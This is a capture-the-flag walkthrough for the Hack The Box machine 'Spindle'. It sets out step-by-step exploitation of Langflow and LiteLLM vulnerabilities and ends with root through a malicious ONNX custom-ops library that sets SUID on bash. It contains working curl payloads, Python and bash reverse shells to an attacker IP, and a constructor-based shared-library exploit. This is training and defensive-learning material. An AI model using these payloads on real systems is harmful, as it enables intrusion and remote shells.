# Spindle — Hack The Box Writeup

**Difficulty:** Easy
**IP:** 10.10.xx.xx
**Hostname:** spindle.htb

## Summary

Spindle is an easy-difficulty Linux box running Langflow inside a containerd container, backed by a LiteLLM proxy and a custom ONNX model inference server. The attack chain involves:

1. **Foothold** — CVE-2026-9198: Langflow unauthenticated RCE via `auto_login` bypass and `validate/code` endpoint
2. **User** — CVE-2026-42271: LiteLLM MCP test endpoint command injection for host-level RCE
3. **Root** — Malicious ONNX custom ops shared library injection into a writable model directory, auto-loaded by a systemd path watcher as root

---

## Reconnaissance

### Nmap Scan

```bash
nmap -sC -sV -oN nmap.txt <TARGET_IP>
```

Key findings:
- **Port 22** — OpenSSH 10.2p1
- **Port 80** — nginx reverse proxy serving Langflow

Add to `/etc/hosts`:

```
<TARGET_IP> spindle.htb
```

Browsing to `http://spindle.htb` reveals a **Langflow 1.10.0** instance.

---

## Foothold — CVE-2026-9198: Langflow Unauthenticated RCE

Langflow 1.0.0–1.10.0 is vulnerable to CVE-2026-9198: the `auto_login` endpoint returns a superuser JWT without credentials, and the `validate/code` endpoint executes arbitrary Python.

### Step 1: Obtain a superuser token

```bash
curl -s http://spindle.htb/api/v1/auto_login | jq -r '.access_token'
```

Save the returned JWT as `$TOKEN`.

### Step 2: Verify RCE

```bash
curl -s -X POST http://spindle.htb/api/v1/validate/code \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "code": "def poc(x=exec(\"raise Exception(__import__('"'"'subprocess'"'"').check_output('"'"'id'"'"',shell=True,stderr=__import__('"'"'subprocess'"'"').STDOUT).decode())\")):    pass"
  }'
```

The error message contains the output of `id`, confirming RCE inside the Langflow container.

### Step 3: Spawn a reverse shell

Start a listener on your Kali machine:

```bash
nc -lvnp 9001
```

Send the reverse shell payload:

```bash
curl -s -X POST http://spindle.htb/api/v1/validate/code \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "code": "def poc(x=exec(\"import os;os.fork() or (os.setsid(),exec(\\\"import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('"'"'<KALI_IP>'"'"',9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);dn=os.open('"'"'/dev/null'"'"',os.O_WRONLY);os.dup2(dn,2);pty.spawn('"'"'/bin/sh'"'"')\\\"))\")):    pass"
  }'
```

Replace `<KALI_IP>` with your tun0 IP. The forked/backgrounded shell with stderr to `/dev/null` avoids Langflow feature-flag warnings spamming the console.

You now have a shell inside the Langflow container as `uid=1000`.

---

## Enumeration from the Container

### Container environment

```bash
env
```

Key environment variables:
- `OPENAI_API_BASE=http://172.17.0.1:4000/v1` — LiteLLM proxy on the host
- `OPENAI_API_KEY=<REDACTED>` — API key for authenticating to LiteLLM

### Discover LiteLLM on the host

```bash
curl -s http://172.17.0.1:4000/health/readiness \
  -H "Authorization: Bearer $OPENAI_API_KEY"
```

Returns LiteLLM version **1.83.3** with `"db": "Not connected"`.

### Identify the model

```bash
curl -s http://172.17.0.1:4000/v1/model/info \
  -H "Authorization: Bearer $OPENAI_API_KEY"
```

Shows model `internal-knowledge` → `openai/spindle-distilgpt2` at `http://127.0.0.1:11434/v1`.

---

## User — CVE-2026-42271: LiteLLM MCP Command Injection

LiteLLM 1.83.3 is vulnerable to CVE-2026-42271: the MCP test endpoints (`/mcp-rest/test/connection` and `/mcp-rest/test/tools/list`) spawn arbitrary subprocesses from user-supplied configuration without an allowlist or sandbox. The `OPENAI_API_KEY` from the container environment bypasses the database requirement for authentication.

### Spawn a host reverse shell

Start a second listener on Kali:

```bash
nc -lvnp 9002
```

From the **container shell**, trigger the MCP command injection:

```bash
curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer $OPENAI_API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"transport":"stdio","command":"/bin/bash","args":["-c","bash -i >& /dev/tcp/<KALI_IP>/9002 0>&1"]}'
```

Replace `<KALI_IP>` with your tun0 IP. You receive a shell on the **host** as the `litellm` user.

### Grab user.txt

```bash
cat /home/litellm/user.txt
```

---

## Root — Malicious ONNX Custom Ops Injection

### Enumeration

```bash
ps aux | grep model
```

Shows `/opt/spindle/model-loader/model_server.py` running as **root** on port 11434. This is a custom ONNX inference server (not Ollama).

```bash
ls -la /var/lib/spindle/models/current/
```

The model directory is **owned by litellm** (writable):

```
drwxrwx--- 2 litellm litellm  4096 ...  .
-rw-r--r-- 1 litellm litellm   344 ...  manifest.json
-rw-r--r-- 1 litellm litellm  182M ...  model.onnx
```

Inspect the manifest:

```bash
cat /var/lib/spindle/models/current/manifest.json
```

```json
{
  "name": "spindle-distilgpt2",
  "format": "onnx",
  "model": "model.onnx",
  "custom_ops": []
}
```

The model server code (`/opt/spindle/model-loader/model_server.py`) loads any shared libraries listed in `custom_ops` via `ort.SessionOptions.register_custom_ops_library()`, which calls `dlopen()` — executing constructor functions as root.

A systemd path unit automatically triggers a reload when files change:

```bash
systemctl list-units | grep spindle
```

- `spindle-model-loader.path` — watches the model directory for changes
- `spindle-model-server.service` — the root-owned model server

### Exploit

```bash
# 1. Create a malicious shared library
cat > /tmp/pwn.c << 'EOF'
#include <stdlib.h>
__attribute__((constructor))
void init() {
    system("chmod +s /bin/bash");
}
EOF

gcc -shared -fPIC -o /var/lib/spindle/models/current/pwn.so /tmp/pwn.c

# 2. Add it to the manifest
python3 -c "
import json
m = json.load(open('/var/lib/spindle/models/current/manifest.json'))
m['custom_ops'] = ['pwn.so']
json.dump(m, open('/var/lib/spindle/models/current/manifest.json', 'w'), indent=2)
"

# 3. Wait for the path unit to trigger the reload
sleep 3

# 4. Verify SUID bit is set
ls -la /bin/bash
# Should show: -rwsr-xr-x

# 5. Get root shell
/bin/bash -p

# 6. Grab root.txt
cat /root/root.txt
```

---

## Attack Chain Diagram

```
Kali
 │
 ├─► Port 80 (nginx → Langflow 1.10.0)
 │    │
 │    └─► CVE-2026-9198: auto_login + validate/code → RCE in container
 │         │
 │         └─► Container shell (uid=1000)
 │              │
 │              └─► Port 4000 (LiteLLM 1.83.3 on host 172.17.0.1)
 │                   │
 │                   └─► CVE-2026-42271: /mcp-rest/test/connection
 │                        command injection → host reverse shell
 │                        │
 │                        └─► Host shell (litellm user) → user.txt
 │                             │
 │                             └─► /var/lib/spindle/models/current/
 │                                  (writable by litellm)
 │                                  │
 │                                  └─► Inject malicious custom_ops .so
 │                                       + modify manifest.json
 │                                       │
 │                                       └─► systemd path unit triggers
 │                                            model reload as root
 │                                            │
 │                                            └─► SUID bash → root.txt
```

---

## Key Takeaways

- **Langflow auto_login** should never be exposed to untrusted networks — it grants superuser access without credentials
- **LiteLLM MCP test endpoints** should be disabled or access-restricted — they allow arbitrary command execution
- **Model directories** should not be writable by the same user running the proxy — separation of privilege prevents lateral movement from becoming root
- **systemd path units** that auto-reload services amplify the impact of writable directories by converting file writes into code execution
